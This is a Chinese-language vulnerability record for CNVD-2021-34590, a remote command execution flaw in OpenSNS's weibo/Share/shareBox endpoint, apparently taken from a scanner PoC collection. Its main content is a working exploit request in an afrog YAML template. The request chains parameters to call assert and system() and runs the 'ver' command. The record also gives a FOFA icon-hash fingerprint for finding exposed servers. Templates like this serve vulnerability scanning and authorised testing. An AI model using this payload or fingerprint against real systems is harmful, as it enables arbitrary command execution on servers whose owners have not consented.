---
title: 'CNVD-2021-34590: OpenSNS Application ShareController.class.php 远程命令执行漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: OpenSNS Application
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-34590.yaml
biupoc_url: https://poc.biu.life/ti/y3gg4V-fQ9TNQGmWkDBl6yOEi1b-RVIUzy1nhQ2gfQ96Wo1lb9RBV8jjPfKMABWiFkovuplCSrYojzr9gUMnrf6AlPxBPv13xPjtZSID5E8ojsf3tt8yDn0mkKY1UUiA_0YYayS__1YT3-dk-6szYdJ3
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-34590
- https://avd.aliyun.com/detail?id=AVD-2021-894881
- https://blog.csdn.net/qq_48985780/article/details/122215945
- https://blog.csdn.net/blue42/article/details/153443415
- https://www.wlaqsys.com/archives/5249
---

# CNVD-2021-34590: OpenSNS Application ShareController.class.php 远程命令执行漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/y3gg4V-fQ9TNQGmWkDBl6yOEi1b-RVIUzy1nhQ2gfQ96Wo1lb9RBV8jjPfKMABWiFkovuplCSrYojzr9gUMnrf6AlPxBPv13xPjtZSID5E8ojsf3tt8yDn0mkKY1UUiA_0YYayS__1YT3-dk-6szYdJ3) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：OpenSNS Application
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

OpenSNS 存在远程命令执行漏洞，攻击者通过漏洞发送特定的请求包可以执行任意命令fofa: icon_hash="1167011145"

## PoC

```yaml
id: CNVD-2021-34590

info:
  name: OpenSNS Application ShareController.class.php 远程命令执行漏洞
  author: daffainfo
  severity: critical
  description: |-
    OpenSNS 存在远程命令执行漏洞，攻击者通过漏洞发送特定的请求包可以执行任意命令
    fofa: icon_hash="1167011145"
  reference:
    - https://github.com/Threekiii/Awesome-POC/blob/master/CMS%E6%BC%8F%E6%B4%9E/OpenSNS%20Application%20ShareController.class.php%20%E8%BF%9C%E7%A8%8B%E5%91%BD%E4%BB%A4%E6%89%A7%E8%A1%8C%E6%BC%8F%E6%B4%9E.md
  tags: cnvd,cnvd2021,rce
  created: 2021/10/23

rules:
  r0:
    request:
      method: GET
      path: /index.php?s=weibo/Share/shareBox&query=app=Common%26model=Schedule%26method=runSchedule%26id[status]=1%26id[method]=Schedule-%3E_validationFieldItem%26id[4]=function%26[6][]=%26id[0]=cmd%26id[1]=assert%26id[args]=cmd=system(ver)
    expression: response.status == 200 && response.body.bcontains(b'分享至微博') && response.body.bcontains(b'<img src="/Application/Weibo/Static/images/share_default.png">')
expression: r0()
```

独立文件：[`pocs/2025/2025_cnvd-2021-34590-opensns-application-sharecontroller-class-php-远程命令执行漏洞.yaml`](../../pocs/2025/2025_cnvd-2021-34590-opensns-application-sharecontroller-class-php-远程命令执行漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/CNVD/2021/CNVD-2021-34590.yaml
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-34590
- https://avd.aliyun.com/detail?id=AVD-2021-894881
- https://blog.csdn.net/qq_48985780/article/details/122215945
- https://blog.csdn.net/blue42/article/details/153443415
- https://www.wlaqsys.com/archives/5249
